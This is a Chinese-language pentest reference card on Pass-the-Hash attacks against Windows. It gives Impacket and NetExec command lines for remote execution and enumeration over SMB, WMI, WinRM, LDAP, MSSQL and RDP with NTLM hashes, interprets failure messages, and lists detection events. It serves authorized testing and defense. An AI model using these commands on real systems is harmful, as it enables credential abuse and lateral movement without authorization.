# Pass-the-Hash 哈希认证（R-WIN-12）

- 服务：SMB、WMI、WinRM、LDAP、MSSQL、RDP 等 NTLM 认证入口 ｜ 端口：445/tcp、135/tcp、5985/5986/tcp、389/636/tcp、1433/tcp、3389/tcp（按目标协议） ｜ 动作：使用 NTLM 哈希代替明文口令完成认证、按协议选择 Impacket/NetExec 参数、识别格式与权限失败分支 ｜ 工具：`impacket-psexec`、`impacket-smbexec`、`impacket-wmiexec`、`impacket-atexec`（Impacket 0.13.1）、`nxc`（NetExec 1.5.1） ｜ 适用系统与版本：面向 Windows 10/11、Windows Server 与 AD 域环境；Impacket 0.13.1 与 NetExec 1.5.1 在 WSL Kali 本地核对帮助 ｜ 前提：已取得有效 NTLM NT 哈希（32 位十六进制）并获授权；目标允许 NTLM 认证、对应协议端口可达；哈希只证明持有对应凭据，账户仍需具备目标服务权限；仅在授权隔离环境执行并核对失败次数 ｜ 占位符：`<TARGET>`、`<DC_IP>`、`<PORT>`、`<USER>`、`<DOMAIN>`、`<LMHASH>`、`<NTHASH>`、`<COMMAND>` ｜ 证据状态：文档核对

## Impacket 哈希认证路径

`impacket-psexec -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：目标 445/tcp 可达、允许 NTLM 认证、账户具备管理员权限且已取得 LM/NT 哈希对时使用。
作用：通过 SMB/SCM 上传临时服务并远程执行命令；认证成功不等于命令执行成功，仍需核对服务创建、输出回读与清理。
`impacket-psexec -port <PORT> -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：目标 SMB 使用非默认端口或隔离靶场显式指定端口时使用。
作用：指定 SMB 端口并使用哈希认证；端口错误会在连接阶段失败，不会进入服务创建阶段。
`impacket-smbexec -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：目标允许 SMB 管理共享与远程服务创建，且已有有效哈希时使用。
作用：以临时服务与共享输出文件方式执行命令；与 PSExec 类似会在目标留下服务、共享临时文件与日志痕迹。
`impacket-wmiexec -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：目标 135/tcp 与 WMI/DCOM 可用、账户具备远程 WMI 权限且允许 NTLM 哈希认证时使用。
作用：通过 WMI 远程创建进程并用 SMB 共享回读输出；失败时区分 WMI 连接失败、认证失败与共享不可写。
`impacket-atexec -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：目标任务计划 RPC 可用、账户具备相应权限且已获授权创建临时任务时使用。
作用：通过任务计划远程执行命令并读取 `%windir%\Temp` 输出；测试后必须确认任务与临时文件已清理。
`impacket-psexec -hashes <LMHASH>:<NTHASH> -dc-ip <DC_IP> <DOMAIN>/<USER>@<TARGET> <COMMAND>`
条件：需要显式指定域控 IP 解析、且目标允许 NTLM 认证时使用。
作用：在保持哈希认证的同时固定域控地址；格式错误会返回哈希解析错误，应核对是否为 NT 哈希而非口令或其他散列。

## NetExec 哈希认证路径

`nxc smb <TARGET> -u <USER> -d <DOMAIN> -H <NTHASH>`
条件：目标 445/tcp 可达、域账户允许 NTLM 认证且已取得 32 位 NT 哈希时使用。
作用：使用域账户与 NT 哈希进行 SMB 认证并输出目标主机信息；`-H` 只接受 NTLM 哈希，不接受明文口令。
`nxc smb <TARGET> -u <USER> -H <NTHASH> --local-auth`
条件：目标是本地账户（非域账户）且允许本地 NTLM 认证时使用。
作用：以本地 SAM 账户语义认证；域环境使用 `--local-auth` 往往无法匹配域账户，应改用 `-d <DOMAIN>` 后重试。
`nxc smb <TARGET> -u <USER> -d <DOMAIN> -H <NTHASH> --shares --users --groups`
条件：认证已成功且需要在授权范围内枚举共享、用户和组时使用。
作用：在一次连接中汇总 SMB 枚举结果；枚举范围与账户权限相关，`STATUS_ACCESS_DENIED` 表示权限不足而非哈希无效。
`nxc winrm <TARGET> -u <USER> -d <DOMAIN> -H <NTHASH>`
条件：目标开启 WinRM（5985/5986）且允许 NTLM 哈希认证时使用。
作用：以哈希登录 WinRM；目标仅允许 Kerberos 或禁用 NTLM 时会在认证阶段失败，可改用 Kerberos 票据流程。
`nxc ldap <TARGET> -u <USER> -d <DOMAIN> -H <NTHASH>`
条件：目标 LDAP/LDAPS 可达且允许 NTLM 认证时使用。
作用：使用 NTLM 哈希进行 LDAP 绑定与目录查询；若目标要求 LDAP 签名或通道绑定，可能返回签名/通道绑定相关错误。
`nxc mssql <TARGET> -u <USER> -d <DOMAIN> -H <NTHASH> --port <PORT> -q "SELECT @@VERSION"`
条件：目标 MSSQL 实例可达、允许 Windows/NTLM 认证且账户具备登录权限时使用。
作用：以哈希完成 MSSQL 认证并执行只读查询；混合模式 SQL 账户、仅 Windows 认证或端口不同都可能导致登录失败。
`nxc rdp <TARGET> -u <USER> -d <DOMAIN> -H <NTHASH>`
条件：目标允许 Restricted Admin 且账户具备管理员权限时使用；普通 RDP 场景不会直接接受哈希。
作用：尝试以哈希进行 RDP 认证；目标禁用 Restricted Admin、要求 NLA 或账户无管理员权限时会失败。

## 帮助核对与失败判读

`impacket-psexec -h`
条件：需要核对当前 Impacket 版本支持的 `-hashes`、`-port`、`-k`、`-no-pass` 等参数时使用。
作用：输出帮助并确认哈希格式为 `LMHASH:NTHASH`；不同脚本的默认协议与输出机制不同，不能只凭工具名称判断行为。
`nxc smb --help`
条件：需要核对 NetExec 版本的 `-H`、`--local-auth`、`-d`、`-k`、协议枚举选项时使用。
作用：显示 SMB 协议子命令参数；帮助中 `-H` 接收一个或多个哈希，`--local-auth` 与 `-d` 互斥选择认证语义。

判读：本卡仅完成 Impacket 0.13.1 与 NetExec 1.5.1 的帮助、参数与失败文案核对，未对任何 Windows 目标进行真实认证。Pass-the-Hash 的成立条件不是单独一个哈希，而是目标允许 NTLM、协议接受 NTLM 认证、账户在目标上具备权限，以及凭据或会话与目标匹配；应把“哈希格式错误”“认证失败”“权限不足”“端口不可达”四类分支分开记录。

## 预期输出与失败分支

- 哈希格式错误（非 `LMHASH:NTHASH`、长度不是 32 位 NT 哈希或包含非法字符）：工具在认证前报解析错误；核对哈希来源与格式，不要把口令误填为哈希。
- `STATUS_LOGON_FAILURE`、`Logon failure` 或 `NT_STATUS_LOGON_FAILURE`：用户、域、哈希不匹配，账户禁用/锁定，或目标不允许 NTLM 认证；确认账户状态并避免导致锁定。
- `STATUS_ACCESS_DENIED`、`Access is denied` 或 `rpc_s_access_denied`：认证可能已通过但账户缺少目标服务/共享/远程管理权限；不要误判为哈希错误。
- `STATUS_ACCOUNT_LOCKED_OUT` 或 `STATUS_PASSWORD_EXPIRED`：账户状态限制；停止重试并联系授权方核对账户策略。
- `Connection refused`、`Connection timed out`：目标端口不可达、协议未监听或防火墙阻断；先做网络与端口核对。
- 目标要求 Kerberos、禁用 NTLM 或启用 NTLM 审计/限制：哈希登录会失败或只产生受限访问；应核对认证策略，不能通过反复尝试绕过。
- SMB 签名、LDAP 签名/通道绑定或 WinRM 策略拒绝：即使哈希正确也会被协议安全要求阻断；这是策略分支而非凭据错误。
- 远程执行返回权限不足或临时服务/任务无法创建：哈希仅完成认证，执行仍受账户特权、UAC 远程限制与终端安全策略约束。

## 对应检测观测

- Security 4624（登录类型 3，网络登录）、4625（失败登录）、4672（管理员特权分配）与 4776（NTLM 凭据验证）是主要身份日志入口；具体是否记录 4776 取决于主体的登录类型与审计配置。
- Pass-the-Hash 与普通 NTLM 网络登录在单条 4624 中通常难以直接区分；应结合异常来源主机、短时间内多协议认证、账户基线、NTLM 审计（如 NTLM 出站限制与审计事件）及 EDR 内存/凭据访问告警综合判断。
- Sysmon 事件 1（远程执行产生的进程）、事件 3（网络连接）与事件 11/17/18（共享临时文件、命名管道）可补充横向执行链；Impacket 类工具常伴随服务、任务或共享临时文件。
- SMB/RPC/WinRM/LDAP/MSSQL 日志：目标协议登录失败、匿名/低权限绑定、异常 LDAP 查询或大量共享枚举；关注与授权测试窗口对应的来源 IP 与账户。
- EDR/AV 可能对 LSASS 读取、凭证注入、远程服务创建或工具特征产生独立告警；应将网络日志与端点告警关联，不只依赖单一 4624 事件。

## 来源与许可

- Impacket 0.13.1：`impacket-psexec -h` 等帮助与脚本参数核对（WSL Kali，2026-12-23）；哈希格式 `LMHASH:NTHASH` 与远程执行机制来自本地帮助及对应脚本说明。
- NetExec 1.5.1：`nxc smb/winrm/ldap/mssql/rdp --help` 参数核对（WSL Kali，2026-12-23）；哈希参数 `-H`、`--local-auth`、`-d`、`-k` 来自本机帮助。
- Microsoft 文档：NTLM 认证、Windows 安全审计登录事件、Restricted Admin、LDAP 签名与通道绑定；Defender/EDR 凭据访问检测模型。
- 许可：Impacket 按其仓库 Apache-2.0 许可；NetExec 按其仓库 BSD-2-Clause 许可；Microsoft 文档按其 CC BY 4.0 条款；本卡仅用于已授权隔离环境。
